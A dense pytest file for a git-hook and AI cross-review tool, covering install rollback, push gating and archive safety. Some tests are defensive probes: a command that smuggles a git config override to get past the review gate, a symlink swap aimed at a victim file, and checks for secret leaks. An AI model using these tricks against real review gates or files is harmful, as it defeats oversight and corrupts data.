 try:
  _wbv34.install_pre_push_hook_at(hd34,pp34)
 except(RuntimeError,ValueError):raised_ov=True
 assert raised_ov;assert(hd34/'pre-push').is_symlink()and os.readlink(hd34/'pre-push') ==huge_rel;assert not list(hd34.glob('pre-push.wb-chained*'));ch34=tmp_path/'clean-h34';txd34=ch34/'.cache/factorio-workbench/install-tx';txd34.mkdir(parents=True);(txd34/'pending.json').write_text(json.dumps({'ts':_t34.time() -500.0,'tx_id':'old','home':str(ch34)}));_wbclean34.clean_dev_caches(home_dir=ch34,tmp_dir=tmp_path/'empty-t34',dry_run=True);assert not(txd34/'.tx.lock').exists();rg_mod34=_load_script('rg_r34',REPO/'hooks'/'review-gate.py');assert rg_mod34.handle({'tool':'shell','command':'GIT_CONFIG_COUNT=1 REVIEW_SKIP="x" gh pr create --title t'})is not None;assert rg_mod34.handle({'tool':'shell','command':'REVIEW_SKIP="one-line fix" gh pr create --title t'})is None

def test_round35_codex_final_signoff(tmp_path:Path):
 import io as _io,sys as _sys
 for sp35 in(str(REPO),str(REPO/'lib')):
  if sp35 not in _sys.path:_sys.path.insert(0,sp35)
 import wbverify as _wbv35;arch_mod=_load_script('arch_r35',REPO/'bin'/'wb-archive-lab');cr_mod=_load_script('cr_r35',REPO/'bin'/'cross-review');rg_mod=_load_script('rg_r35',REPO/'hooks'/'review-gate.py');real_git=REAL_GIT;h_g=tmp_path/'h-g35';env_g=_ec(h_g);ug=h_g/'user-ghooks';ug.mkdir(parents=True);_stub(ug/'pre-push',"#!/bin/sh\necho 'USER_GLOBAL_PP_REJECT' >&2\nexit 1\n");_stub(ug/'pre-commit',"#!/bin/sh\necho 'USER_GLOBAL_PC_REJECT' >&2\nexit 1\n");_run_ok([real_git,'config','--file',str(h_g/'.gitconfig'),'core.hooksPath',str(ug)],env_g);bare_g=tmp_path/'bg35.git';_init_bare(bare_g,env_g);p_g=h_g/'code/p-glob';p_g.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env_g,'init','-q','-b','main',str(p_g));_setup_repo_cfg(p_g,bare_g,env_g);(p_g/'a.txt').write_text('v1\n');_g(real_git,p_g,env_g,'add','a.txt');_g(real_git,p_g,env_g,'commit','--no-verify','-q','-m','init');_stub(p_g/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');_inst_ok(env_g);assert _run_t([real_git,'-C',str(p_g),'config','--local','--get','core.hooksPath'],env_g).returncode!=0;(p_g/'a.txt').write_text('v2\n');_g(real_git,p_g,env_g,'add','a.txt');r_pc=_run_t([real_git,'-C',str(p_g),'commit','-m','c2'],env_g);assert r_pc.returncode!=0 and 'USER_GLOBAL_PC_REJECT' in r_pc.stderr;_g(real_git,p_g,env_g,'commit','--no-verify','-q','-m','c2');r_pp=_run_t([real_git,'-C',str(p_g),'push','origin','main'],dict(env_g,REVIEW_SKIP='test'));assert r_pp.returncode!=0 and 'USER_GLOBAL_PP_REJECT' in r_pp.stderr;h_tx=tmp_path/'h-tx35';env_tx=dict(_ec(h_tx),WB_INSTALL_TX_ID='tx35');p_tx=h_tx/'code/p-lockrb';p_tx.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env_tx,'init','-q','-b','main',str(p_tx));_stub(p_tx/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');assert _run_t([str(REPO/'install.sh')],env_tx).returncode==0;(p_tx/'.git/config.lock').write_text('locked\n');r_c1=_run_t([str(REPO/'install.sh'),'check'],dict(env_tx,WB_SIMULATE_CHECK_FAIL='1'));assert r_c1.returncode!=0 and(h_tx/'.local/bin/wb-git-pre-push').is_file();assert(h_tx/'.cache/factorio-workbench/install-tx/pending.json').is_file();(p_tx/'.git/config.lock').unlink();r_c2=_run_t([str(REPO/'install.sh'),'check'],env_tx);assert r_c2.returncode!=0 and(not(h_tx/'.local/bin/wb-git-pre-push').exists());assert not(p_tx/'.git/hooks/pre-push').exists()and(not(p_tx/'.git/hooks/.wb-preserved-hookspath.json').exists());assert _run_t([real_git,'-C',str(p_tx),'config','--local','--get','core.hooksPath'],env_tx).returncode!=0;assert not(h_tx/'.cache/factorio-workbench/install-tx/pending.json').exists();vt_e,hb_e,_=cr_mod.evaluate_review_verdict([cr_mod.ReviewerOutcome('codex','codex',None,'ok','Verdict: ISSUES\n### Major\n','',0.1)],2,'gemini',round2_eligible=True);assert vt_e=='issues' and hb_e is True;h_r2=tmp_path/'h-r2e';env_r2=_ec(h_r2);_inst_ok(env_r2);cr_r2=_lbin(h_r2,'cross-review');bare_r2=tmp_path/'br2e.git';_init_bare(bare_r2,env_r2);p_r2=h_r2/'code/p-r2e';p_r2.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env_r2,'init','-q','-b','main',str(p_r2));_setup_repo_cfg(p_r2,bare_r2,env_r2);(p_r2/'x.txt').write_text('1\n');_gac(p_r2,env_r2,'c1','.');_push_seed(p_r2,env_r2,'main');(p_r2/'x.txt').write_text('2\n');_gac(p_r2,env_r2,'c2','.');_stub(h_r2/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Major:** fix x.txt:1\\n'\n");assert _rc0([cr_r2,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p_r2),'--diff','origin/main...HEAD','--round','1'],env_r2);notes_r2=tmp_path/'r2e-notes.md';notes_r2.write_text('Resolved Major 1.\n');_stub(h_r2/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n'\n");assert _rc0([cr_r2,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p_r2),'--diff','origin/main...HEAD','--round','2','--notes',str(notes_r2)],env_r2);assert _run_t([real_git,'-C',str(p_r2),'push','origin','main'],env_r2).returncode!=0
 for bad_ok in('Verdict: OK trailing caveat','Verdict: OK\nI found a major issue in install.py that deletes user files.','Verdict: OK\nUnexplained commentary about install.py:42.','Verdict: OK\n### Major\n'):
  assert not cr_mod._is_consistent_ok(bad_ok),bad_ok;vt_b,hb_b,_=cr_mod.evaluate_review_verdict([cr_mod.ReviewerOutcome('codex','codex',None,'ok',bad_ok,'',0.1)],1,'gemini');assert vt_b=='issues' and hb_b is True,bad_ok
 assert cr_mod._is_consistent_ok('Verdict: OK\n### Blocker\nNone\n### Major\nNone\n');p_inc=tmp_path/'p-inc';_g(real_git,tmp_path,env_g,'init','-q','-b','main',str(p_inc));(p_inc/'.git/broken.cfg').write_text('[bad\n');(p_inc/'.git/config').write_text((p_inc/'.git/config').read_text() +'\n[include]\n\tpath = broken.cfg\n');assert _wbv35.inspect_repo_local_hooks_fast(p_inc)['indeterminate']is True;h_bad=tmp_path/'h-bad35';env_bad=_ec(h_bad);(h_bad/'code/corrupt').mkdir(parents=True);(h_bad/'code/corrupt/.git').write_text('gitdir: /nonexistent/gitdir\n');assert _run_t([str(REPO/'install.sh')],env_bad).returncode!=0;assert not(h_bad/'.gitconfig').exists()or 'hooksPath' not in(h_bad/'.gitconfig').read_text();s35=tmp_path/'s35';s35.mkdir();(s35/'new.txt').write_text('NEW\n');d35=tmp_path/'vault35/Plans/d35';d35.mkdir(parents=True);(d35/'01_first.txt').write_text('FIRST\n');(d35/'02_second.txt').write_text('SECOND\n');orig_ul=os.unlink;ul_calls= [0]

 def _mut_after_first_unlink(p_arg, *a, **kw):
  res=orig_ul(p_arg, *a, **kw)
  if str(p_arg) =='01_first.txt' and ul_calls[0] ==0 and('dir_fd' in kw):ul_calls[0] +=1;mfd_u=os.open('02_second.txt',os.O_WRONLY|os.O_TRUNC,dir_fd=kw['dir_fd']);os.write(mfd_u,b'MUTATED_MID_CLEANUP\n');os.close(mfd_u)
  return res
 err_buf=_io.StringIO();old_va,old_h,old_st,old_err= (os.environ.get('VAULT_DIR'),os.environ.get('HOME'),os.environ.get('FACTORIO_WB_STATE'),_sys.stderr);os.environ['VAULT_DIR'],os.environ['HOME'],os.environ['FACTORIO_WB_STATE'],_sys.stderr= (str(tmp_path/'vault35'),str(tmp_path),str(tmp_path/'st35'),err_buf);os.unlink=_mut_after_first_unlink
 try:
  assert arch_mod.main([str(s35),str(d35),'--overwrite']) ==0
 finally:
  os.unlink=orig_ul;_sys.stderr=old_err
  for k_e,v_e in(('VAULT_DIR',old_va), ('HOME',old_h), ('FACTORIO_WB_STATE',old_st)):
   if v_e is None:os.environ.pop(k_e,None)
   else:os.environ[k_e] =v_e
 w_txt=err_buf.getvalue();assert 'partial' in w_txt.lower()and 'untouched' not in w_txt.lower(),w_txt;assert any((p.read_text() =='MUTATED_MID_CLEANUP\n' for p in list((tmp_path/'st35').rglob('02_second.txt')) +list((tmp_path/'vault35').rglob('02_second.txt'))));h_ch=tmp_path/'h-ch35';env_ch=_ec(h_ch);bare_c=tmp_path/'bc35.git';_init_bare(bare_c,env_ch);p_c=h_ch/'code/p-ch';p_c.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env_ch,'init','-q','-b','main',str(p_c));_setup_repo_cfg(p_c,bare_c,env_ch);(p_c/'scripts').mkdir();_stub(p_c/'scripts/helper.sh','#!/bin/sh\necho HELPER_OK\n');_stub(p_c/'.git/hooks/pre-push','#!/bin/sh\n[ "$(basename "$0")" = "pre-push" ] || exit 11\n"$(dirname "$0")/../../scripts/helper.sh" || exit 12\necho ok > "$(dirname "$0")/ran-sibling.stamp"\nexit 0\n');(p_c/'f.txt').write_text('1\n');_gac(p_c,env_ch,'init','.');_inst_ok(env_ch);assert _rc0([_lbin(h_ch,'wb-git-pre-push'),'install','--repo',str(p_c)],env_ch);assert _run_t([real_git,'-C',str(p_c),'push','origin','main'],dict(env_ch,REVIEW_SKIP='t')).returncode==0;assert(p_c/'.git/hooks/ran-sibling.stamp').is_file();(p_c/'SHA256SUMS').write_text('0'*64+'  f.txt\n');_gac(p_c,env_ch,'add m','SHA256SUMS');m_oid=subprocess.check_output([real_git,'-C',str(p_c),'rev-parse','HEAD:SHA256SUMS'],env=env_ch).decode().strip();assert _wbv35._read_blobs_batched(str(p_c), [m_oid],max_blob_bytes=4)is None;deny_in=rg_mod.handle({'tool':'shell','command':'GIT_CONFIG_COUNT=1 gh pr create --title t'});assert deny_in is not None and 'REVIEW_SKIP' not in deny_in['reason']

def test_round36_codex_final_signoff(tmp_path:Path):
 import sys as _sys,time as _t36
 for sp36 in(str(REPO),str(REPO/'lib')):
  if sp36 not in _sys.path:_sys.path.insert(0,sp36)
 import install as _inst36,wbclean as _wbc36,wbverify as _wbv36;arch_mod=_load_script('arch_r36',REPO/'bin'/'wb-archive-lab');real_git=REAL_GIT;h1=tmp_path/'h1-36';env1=dict(_ec(h1),WB_INSTALL_TX_ID='tx36');p1=h1/'code/p1';p1.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env1,'init','-q','-b','main',str(p1));_stub(p1/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');assert _run_t([str(REPO/'install.sh')],env1).returncode==0;(p1/'.git/config.lock').write_text('lk\n');assert _run_t([str(REPO/'install.sh'),'check'],dict(env1,WB_SIMULATE_CHECK_FAIL='1')).returncode!=0;pend_p=h1/'.cache/factorio-workbench/install-tx/pending.json';pdoc=json.loads(pend_p.read_text());pdoc['ts'] =_t36.time() -301.0;pend_p.write_text(json.dumps(pdoc));_wbc36.clean_dev_caches(home_dir=h1,tmp_dir=tmp_path/'et36',dry_run=False);assert pend_p.is_file();assert _run_t([str(REPO/'install.sh')],env1).returncode!=0 and pend_p.is_file();(p1/'.git/config.lock').unlink();assert _run_t([str(REPO/'install.sh'),'check'],_ec(h1)).returncode!=0;assert not pend_p.exists()and(not(h1/'.local/bin/wb-git-pre-push').exists())and(not(p1/'.git/hooks/pre-push').exists());h2=tmp_path/'h2-36';env2=_ec(h2);p2=h2/'code/p2';p2.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env2,'init','-q','-b','main',str(p2));_stub(p2/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');orig_rec=_wbv36.record_repo_hook_install;old_env2=os.environ.copy()

 def _fail_rec_and_lock(*a, **kw):
  (p2/'.git/config.lock').write_text('lk2\n');raise RuntimeError('simulated registry failure')
 os.environ.update(env2);_wbv36.record_repo_hook_install=_fail_rec_and_lock
 try:
  assert _inst36.main(['install']) !=0
 finally:_wbv36.record_repo_hook_install=orig_rec;os.environ.clear();os.environ.update(old_env2)
 assert(h2/'.local/bin/wb-git-pre-push').is_file()and(h2/'.cache/factorio-workbench/install-tx/pending.json').is_file();(p2/'.git/config.lock').unlink();assert _run_t([str(REPO/'install.sh'),'check'],env2).returncode!=0;assert not(h2/'.local/bin/wb-git-pre-push').exists()and(not(p2/'.git/hooks/pre-push').exists());assert _run_t([real_git,'-C',str(p2),'config','--local','--get','core.hooksPath'],env2).returncode!=0;p_many=tmp_path/'p-many';_g(real_git,tmp_path,env1,'init','-q','-b','main',str(p_many));many_dir=tmp_path/'many-src';many_dir.mkdir();many_paths= []
 for i in range(2500):mp_i=many_dir/f'm_{i}.txt';mp_i.write_text(f'manifest-{i}\n');many_paths.append(str(mp_i))
 oids_m=subprocess.check_output([real_git,'-C',str(p_many),'hash-object','-w','--stdin-paths'],input=('\n'.join(many_paths) +'\n').encode(),env=env1).decode().splitlines();got_m=_wbv36._read_blobs_batched(str(p_many),oids_m,timeout=10.0);assert got_m is not None and len(got_m) ==2500;s_mnt=tmp_path/'s-mnt36';(s_mnt/'nested').mkdir(parents=True);(s_mnt/'nested/leak.txt').write_text('MOUNTED_SECRET\n');d_mnt=tmp_path/'v36/Plans/out';orig_stx36=arch_mod._linux_statx_mnt_info;old_e36=os.environ.copy();os.environ.update({'VAULT_DIR':str(tmp_path/'v36'),'HOME':str(tmp_path),'FACTORIO_WB_STATE':str(tmp_path/'st36')});arch_mod._linux_statx_mnt_info=lambda dfd,nm='': (200 if nm=='nested' else 100,nm=='nested')
 try:
  assert arch_mod.main([str(s_mnt),str(d_mnt)]) ==2 and(not d_mnt.exists())
 finally:arch_mod._linux_statx_mnt_info=orig_stx36;os.environ.clear();os.environ.update(old_e36)
 h_lg=tmp_path/'h-lg36';env_lg=_ec(h_lg);_inst_ok(env_lg);bare_lg=tmp_path/'blg.git';_init_bare(bare_lg,env_lg);p_lg=h_lg/'code/p-lg';p_lg.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env_lg,'init','-q','-b','main',str(p_lg));_setup_repo_cfg(p_lg,bare_lg,env_lg)
 for idx_f in range(550):(p_lg/f'pad_{idx_f:04d}.txt').write_text('x\n')
 (p_lg/'scripts').mkdir();_stub(p_lg/'scripts/helper.sh','#!/bin/sh\nexit 0\n');(p_lg/'.git/hooks/state.txt').write_text('v1\n');_stub(p_lg/'.git/hooks/pre-push','#!/bin/sh\n"$(dirname "$0")/../../scripts/helper.sh" || exit 21\nd=$(dirname "$0")\necho v2 > "$d/.st.tmp" && mv "$d/.st.tmp" "$d/state.txt"\nexit 0\n');_gac(p_lg,env_lg,'init550','.');assert _rc0([_lbin(h_lg,'wb-git-pre-push'),'install','--repo',str(p_lg)],env_lg);assert _run_t([real_git,'-C',str(p_lg),'push','origin','main'],dict(env_lg,REVIEW_SKIP='lg')).returncode==0;assert(p_lg/'.git/hooks/state.txt').read_text() =='v2\n';_run_ok([_lbin(h_lg,'wb-memory'),'add','Private Lg Rule','--tags','vulkan,shader','--body','PRIVATE_LG_ONLY_SECRET','--cwd',str(p_lg)],env_lg);hook_mi=str(h_lg/'.local/share/factorio-workbench/hooks/memory-inject.py');r_nocwd=subprocess.run([hook_mi],input=json.dumps({'hook_event_name':'UserPromptSubmit','session_id':'nc1','prompt':'check vulkan shader'}),cwd=str(p_lg),env=dict(env_lg,WB_HOOK_ADAPTER='codex',WB_ALLOW_UNTAGGED_MEMORIES='1'),capture_output=True,text=True);assert 'PRIVATE_LG_ONLY_SECRET' not in r_nocwd.stdout;_g(real_git,p_lg,env_lg,'checkout','-q','-b','side36');(p_lg/'side36.txt').write_text('s\n');_gac(p_lg,env_lg,'side commit','side36.txt');patch36=subprocess.check_output([real_git,'-C',str(p_lg),'format-patch','-1','--stdout','HEAD'],env=env_lg);_g(real_git,p_lg,env_lg,'checkout','-q','main');(p_lg/'main36.txt').write_text('m\n');_gac(p_lg,env_lg,'main commit','main36.txt');_stub(p_lg/'.git/hooks/commit-msg','#!/bin/sh\necho CM_REJECT >&2\nexit 1\n');_stub(p_lg/'.git/hooks/applypatch-msg','#!/bin/sh\ncm="$(git rev-parse --git-path hooks/commit-msg)"\n[ -x "$cm" ] && exec "$cm" "$@"\nexit 0\n');r_mrg=_run_t([real_git,'-C',str(p_lg),'merge','--no-ff','-m','m','side36'],env_lg);assert r_mrg.returncode!=0 and 'CM_REJECT' in r_mrg.stderr;_run_t([real_git,'-C',str(p_lg),'merge','--abort'],env_lg);r_am=subprocess.run([real_git,'-C',str(p_lg),'am'],input=patch36,env=env_lg,capture_output=True,text=False);assert r_am.returncode!=0 and b'CM_REJECT' in r_am.stderr

def test_round37_codex_final_signoff(tmp_path:Path):
 import hashlib as _hl37,sys as _sys,time as _t37
 for sp37 in(str(REPO),str(REPO/'lib')):
  if sp37 not in _sys.path:_sys.path.insert(0,sp37)
 import install as _inst37,wbmemory as _wbm37,wbverify as _wbv37;cr_mod=_load_script('cr_r37',REPO/'bin'/'cross-review');wbm_bin_mod=_load_script('wbmb_r37',REPO/'bin'/'wb-memory');real_git=REAL_GIT;h1=tmp_path/'h1-37';env1=_ec(h1);_inst_ok(env1);b1=tmp_path/'b1-37.git';_init_bare(b1,env1);p1=h1/'code/p1';p1.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env1,'init','-q','-b','main',str(p1));_setup_repo_cfg(p1,b1,env1);(p1/'a.txt').write_text('1\n');_gac(p1,env1,'init','.');(p1/'.git/hooks/sib_dir').mkdir(parents=True,exist_ok=True);(p1/'.git/hooks/sib_dir/keep.txt').write_text('DO_NOT_DELETE\n');(p1/'.git/hooks/conc.txt').write_text('USER_V1\n')
 _stub(p1/'.git/hooks/pre-push',f"""#!/bin/sh\n[ "$(basename "$0")" = "pre-push" ] || exit 11\nd=$(dirname "$0")\nrm -f "$d/sib_dir"\necho USER_CONC_EDIT > {str(p1/'.git/hooks/conc.txt')!r}\necho HOOK_STAGED > "$d/.c.tmp"\nexit 1\n""")
 assert _rc0([_lbin(h1,'wb-git-pre-push'),'install','--repo',str(p1),'--preserve-local-hooks'],env1);assert _run_t([real_git,'-C',str(p1),'push','origin','main'],dict(env1,REVIEW_SKIP='t')).returncode!=0;assert(p1/'.git/hooks/sib_dir/keep.txt').is_file()and(p1/'.git/hooks/conc.txt').read_text() =='USER_CONC_EDIT\n';h2=tmp_path/'h2-37';env2=dict(_ec(h2),WB_INSTALL_TX_ID='tx37');p2=h2/'code/p2';p2.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env2,'init','-q','-b','main',str(p2));_stub(p2/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');assert _run_t([str(REPO/'install.sh')],env2).returncode==0;(p2/'.git/config.lock').write_text('lk\n');assert _run_t([str(REPO/'install.sh'),'check'],dict(env2,WB_SIMULATE_CHECK_FAIL='1')).returncode!=0;pend2=h2/'.cache/factorio-workbench/install-tx/pending.json';assert pend2.is_file();assert _run_t([str(REPO/'install.sh'),'uninstall'],_ec(h2)).returncode!=0 and pend2.is_file()and(h2/'.local/bin/wb-git-pre-push').is_file();(p2/'.git/config.lock').unlink();assert _run_t([str(REPO/'install.sh'),'check'],_ec(h2)).returncode!=0 and(not pend2.exists());h_cr=tmp_path/'h-crash37';env_cr=_ec(h_cr);(h_cr/'.gemini').mkdir(parents=True);(h_cr/'.gemini/GEMINI.md').write_text('# Pre-crash user notes\n');r_kill=subprocess.run(['python3','-c',f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install;(os.environ.update({{'WB_SKIP_VAULT_SEED':'1'}}));install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False),_before_replace_hook=lambda _d:(os._exit(99) if str(_d).endswith('AGENTS.md') else None))"],env=env_cr,capture_output=True);assert r_kill.returncode==99 and(h_cr/'.cache/factorio-workbench/install-tx/pending.json').is_file();assert _run_t([str(REPO/'install.sh'),'check'],env_cr).returncode!=0;assert(h_cr/'.gemini/GEMINI.md').read_text() =='# Pre-crash user notes\n';sh_hd=tmp_path/'shared-ext-hd';sh_hd.mkdir();_stub(sh_hd/'pre-push','#!/bin/sh\nexit 0\n');ps1=tmp_path/'ps1';ps2=tmp_path/'ps2'
 for ps in(ps1,ps2):_g(real_git,tmp_path,env1,'init','-q','-b','main',str(ps));_g(real_git,ps,env1,'config','--local','core.hooksPath',str(sh_hd));assert _rc0([_lbin(h1,'wb-git-pre-push'),'install','--repo',str(ps)],env1)
 assert _rc0([_lbin(h1,'wb-git-pre-push'),'uninstall','--repo',str(ps1)],env1);assert _wbv37._is_active_managed_pre_push(sh_hd/'pre-push');assert _rc0([_lbin(h1,'wb-git-pre-push'),'uninstall','--repo',str(ps2)],env1);assert not _wbv37._is_our_managed_hook(sh_hd/'pre-push');assert cr_mod._is_substantive_valid_outcome('Verdict: ISSUES\n### Blocker\n')is False;assert _rc0([_lbin(h1,'wb-git-pre-push'),'uninstall','--repo',str(p1)],env1);(p1/'.git/hooks/pre-push').unlink();_push_seed(p1,env1,'main');cr_bin1=_lbin(h1,'cross-review');(p1/'a.txt').write_text('2\n');_gac(p1,env1,'c2','a.txt');_stub(h1/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Blocker\\n'\n");assert _rc0([cr_bin1,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','1'],env1);notes37=tmp_path/'n37.md';notes37.write_text('Fixed.\n');_stub(h1/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Minor:** nit at a.txt:1\\n'\n");assert _rc0([cr_bin1,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','2','--notes',str(notes37)],env1);assert _run_t([real_git,'-C',str(p1),'push','origin','main'],env1).returncode!=0;_stub(h1/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Major:** real at a.txt:1\\n'\n");assert _rc0([cr_bin1,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','1'],env1);_stub(h1/'.local/bin/codex',"#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n- **Minor:** nit at a.txt:1\\n'\n");assert _rc0([cr_bin1,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','2','--notes',str(notes37)],env1);(p1/'a.txt').write_text('3\n');_gac(p1,env1,'c3','a.txt');assert _rc0([cr_bin1,'--reviewer','codex','--kind','code','--goal','g','--repo',str(p1),'--diff','origin/main...HEAD','--round','2','--notes',str(notes37)],env1);assert _run_t([real_git,'-C',str(p1),'push','origin','main'],env1).returncode!=0;t_lab_dir=tmp_path/'t37';t_lab_dir.mkdir();l37=t_lab_dir/'exec-lab';l37.mkdir();_stub(l37/'run.sh','#!/bin/sh\necho ok\n');v_ov=tmp_path/'v-override37';env_ov=dict(env1,VAULT_DIR=str(v_ov),WB_TMP_DIR=str(t_lab_dir),WB_DEEP_LAB_MIN_BYTES='1');assert _rc0([_lbin(h1,'wb-archive-lab'),str(l37),str(v_ov/'Plans/2026-12-27-exec-lab')],env_ov);arch_sh=v_ov/'Plans/2026-12-27-exec-lab/run.sh';assert os.access(arch_sh,os.X_OK);st_ok=_run_t([_lbin(h1,'wb-status'),'--deep'],env_ov);assert 'exec-lab' not in st_ok.stdout;os.chmod(arch_sh,420);st_lost=_run_t([_lbin(h1,'wb-status'),'--deep'],env_ov);assert 'exec-lab' in st_lost.stdout;sha_a=_hl37.sha256((p1/'a.txt').read_bytes()).hexdigest();(p1/'dup_glb_manifest.json').write_text('{"assets":[{"path":"missing.bin","sha256":"'+'0'*64+'"}],"assets":[{"path":"a.txt","sha256":"'+sha_a+'"}]}');_gac(p1,env1,'dup','dup_glb_manifest.json');assert _wbv37.verify_committed_tree_manifests(str(p1),rev='HEAD',verify_hashes=True)['ok']is False;pid_f=tmp_path/'slow-probe.pid';slow_fac=tmp_path/'slow-fac';_stub(slow_fac,f'#!/bin/sh\nsleep 30 &\ncpid=$!\necho "$$ $cpid" > {str(pid_f)!r}\nexit 0\n');_run_t([_lbin(h1,'wb-status')],dict(env1,FACTORIO_BIN=str(slow_fac),WB_STATUS_BUDGET_MS='200'));assert pid_f.is_file(),'slow probe never started'
 for spid in(int(x)for x in pid_f.read_text().split()if x.isdigit()):
  _t37.sleep(0.05);alive=True
  try:
   os.kill(spid,0)
   if ') Z ' in Path(f'/proc/{spid}/stat').read_text():alive=False
  except(ProcessLookupError,FileNotFoundError):alive=False
  assert not alive,f'slow probe pid {spid} leaked after wb-status deadline!'
 vict=tmp_path/'victim.txt';vict.write_text('SAFE\n');md37=tmp_path/'md37';md37.mkdir(mode=448);(md37/f'.note.md.{os.getpid()}.tmp').symlink_to(vict);wbm_bin_mod._atomic_write_md(md37/'note.md','---\nname: n\n---\nhi\n');assert vict.read_text() =='SAFE\n'

def test_round38_codex_final_signoff(tmp_path:Path):
 import hashlib as _hl38,sys as _sys,time as _t38
 for sp38 in(str(REPO),str(REPO/'lib')):
  if sp38 not in _sys.path:_sys.path.insert(0,sp38)
 import wbconf as _wbc38,wbverify as _wbv38;real_git=REAL_GIT;h1=tmp_path/'h1-38';env1=_ec(h1);(h1/'.gemini').mkdir(parents=True);(h1/'.gemini/GEMINI.md').write_text('# Pre-crash GEMINI\n');(h1/'.gitconfig').write_text('[user]\n\tname = U\n\temail = u@e.com\n');p_pr=h1/'code/p-pres';p_pr.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env1,'init','-q','-b','main',str(p_pr));_stub(p_pr/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');crash_code=f"import os,sys;sys.path.insert(0,{str(REPO)!r});import install,wbverify;orig=wbverify.install_global_git_hooks;wbverify.install_global_git_hooks=lambda *a,**kw:os._exit(98);install.run_install_with_rollback(install.argparse.Namespace(action='install',symlink=False,systemd=False,harnesses=None,dry_run=False,check_after=False,tx_id='',read_only=False))";r_k=subprocess.run(['python3','-c',crash_code],env=env1,capture_output=True);assert r_k.returncode==98;assert _run_t([real_git,'-C',str(p_pr),'config','--local','--get','core.hooksPath'],env1).returncode==0;(h1/'.gitconfig').write_text('[user]\n\tname = U\n\temail = u@e.com\n[alias]\n\tst = status\n');(h1/'vault').mkdir(parents=True,exist_ok=True);(h1/'vault/Open Threads.md').write_text('# User created post-crash thread!\n');assert _run_t([str(REPO/'install.sh'),'check'],env1).returncode!=0;assert(h1/'.gemini/GEMINI.md').read_text() =='# Pre-crash GEMINI\n';assert 'st = status' in(h1/'.gitconfig').read_text();assert(h1/'vault/Open Threads.md').read_text() =='# User created post-crash thread!\n';assert _run_t([real_git,'-C',str(p_pr),'config','--local','--get','core.hooksPath'],env1).returncode!=0;assert not(p_pr/'.git/hooks/pre-push').exists()and(not(h1/'.local/bin/wb-git-pre-push').exists());h2=tmp_path/'h2-38';env2=_ec(h2);_inst_ok(env2);tx_d2=h2/'.cache/factorio-workbench/install-tx';tx_d2.mkdir(parents=True,exist_ok=True);(tx_d2/'pending.json').write_text(json.dumps({'ts':_t38.time(),'home':str(h2.resolve()),'repo_real':str((tmp_path/'other-checkout').resolve()),'tx_id':'foreign-rb','rollback_incomplete':True,'snapshot': {},'post_snapshot':None,'journal': {}}));assert _run_t([str(REPO/'install.sh'),'uninstall'],env2).returncode!=0 and(tx_d2/'pending.json').is_file();(tx_d2/'pending.json').unlink();b_wt=tmp_path/'bwt38.git';_init_bare(b_wt,env2);p_m=h2/'code/pm38';p_m.parent.mkdir(parents=True,exist_ok=True);_g(real_git,tmp_path,env2,'init','-q','-b','main',str(p_m));_setup_repo_cfg(p_m,b_wt,env2);(p_m/'a.txt').write_text('1\n');_gac(p_m,env2,'init','.');_push_seed(p_m,env2,'main');_g(real_git,p_m,env2,'config','extensions.worktreeConfig','true');wt1=tmp_path/'wt1-38';wt2=tmp_path/'wt2-38';sh_wt_hd=tmp_path/'sh-wt-hd38';sh_wt_hd.mkdir();_stub(sh_wt_hd/'pre-push','#!/bin/sh\nexit 0\n')
 for wti,br_n in((wt1,'br1'), (wt2,'br2')):_g(real_git,p_m,env2,'worktree','add','-q','-b',br_n,str(wti),'main');_g(real_git,wti,env2,'config','--worktree','core.hooksPath',str(sh_wt_hd));assert _rc0([_lbin(h2,'wb-git-pre-push'),'install','--repo',str(wti)],env2)
